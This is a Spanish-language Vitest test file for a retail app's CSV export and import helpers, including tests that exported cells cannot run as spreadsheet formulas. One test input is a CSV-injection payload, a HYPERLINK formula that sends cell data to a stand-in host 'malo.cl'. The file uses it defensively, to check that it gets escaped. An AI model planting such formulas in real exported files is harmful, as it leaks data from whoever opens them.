import { describe, expect, it } from 'vitest'
import { armarCsv, leerCsv } from './exportar'

describe('leerCsv', () => {
  it('lee el CSV que arma la propia app, con BOM y punto y coma', () => {
    // Es el reverso exacto de `armarCsv`: si uno cambia, el otro tiene que
    // seguirlo, y este test es el que avisa.
    const csv = armarCsv(
      [
        { encabezado: 'Nombre', valor: (f: { nombre: string; precio: number }) => f.nombre },
        { encabezado: 'Precio', valor: (f: { nombre: string; precio: number }) => f.precio },
      ],
      [{ nombre: 'Coca Cola 1.5L', precio: 1990 }],
    )

    expect(leerCsv(csv)).toEqual([{ nombre: 'Coca Cola 1.5L', precio: '1990' }])
  })

  it('acepta coma como separador: el archivo puede venir del proveedor', () => {
    expect(leerCsv('nombre,precio\nPan,2500')).toEqual([{ nombre: 'Pan', precio: '2500' }])
  })

  it('normaliza los encabezados: "Código" y "codigo" son la misma columna', () => {
    // Exigir que coincidan exacto haría fallar la mitad de los archivos por un
    // tilde o una mayúscula.
    const filas = leerCsv('Código de barras;Stock Mínimo\n7802345000012;10')

    expect(filas[0]).toEqual({ codigodebarras: '7802345000012', stockminimo: '10' })
  })

  it('respeta las comillas: un nombre con punto y coma no parte la fila', () => {
    const filas = leerCsv('nombre;precio\n"Vino tinto; reserva";5990')

    expect(filas[0].nombre).toBe('Vino tinto; reserva')
    expect(filas[0].precio).toBe('5990')
  })

  it('un archivo con solo encabezado no trae filas', () => {
    expect(leerCsv('nombre;precio')).toEqual([])
  })

  it('saltea las líneas en blanco del final, que Excel siempre deja', () => {
    expect(leerCsv('nombre;precio\nPan;2500\n\n')).toHaveLength(1)
  })
})

/**
 * #64 y #93 (revisión del 28-11-2026): un texto que empieza con "=" se
 * ejecutaba como fórmula al abrir el CSV en Excel. Vale para todos los CSV que
 * arma la app: el del contador, el de la bitácora, clientes, productos.
 */
describe('ningún CSV deja pasar fórmulas', () => {
  const columnas = [{ encabezado: 'Nombre', valor: (f: { nombre: string | number }) => f.nombre }]
  const celda = (valor: string | number) => armarCsv(columnas, [{ nombre: valor }]).split('\r\n')[1]

  it('lo que empieza con =, +, -, @, tabulador o retorno sale como texto, con un apóstrofo', () => {
    expect(celda('=HYPERLINK("http://malo.cl?d="&A1;"Ver")')).toBe('"\'=HYPERLINK(""http://malo.cl?d=""&A1;""Ver"")"')
    expect(celda('+56 9 1234 5678')).toBe("'+56 9 1234 5678")
    expect(celda('-2+3')).toBe("'-2+3")
    expect(celda('@SUMA(A1)')).toBe("'@SUMA(A1)")
    expect(celda('\t=1+1')).toBe("'\t=1+1")
    expect(celda('\r=1+1')).toBe('"\'\r=1+1"')
  })

  it('al leerlo de vuelta, el teléfono que empieza con + entra igual que salió', () => {
    const csv = armarCsv(columnas, [{ nombre: '+56 9 1234 5678' }, { nombre: '=1+1' }])
    expect(leerCsv(csv)).toEqual([{ nombre: '+56 9 1234 5678' }, { nombre: '=1+1' }])
  })

  it('lo normal y los montos quedan como estaban', () => {
    expect(celda('Juan Pérez')).toBe('Juan Pérez')
    expect(celda('Pan = 2 kilos')).toBe('Pan = 2 kilos')
    expect(celda(-1000)).toBe('-1000')
    expect(celda(12.5)).toBe('12,5')
  })
})
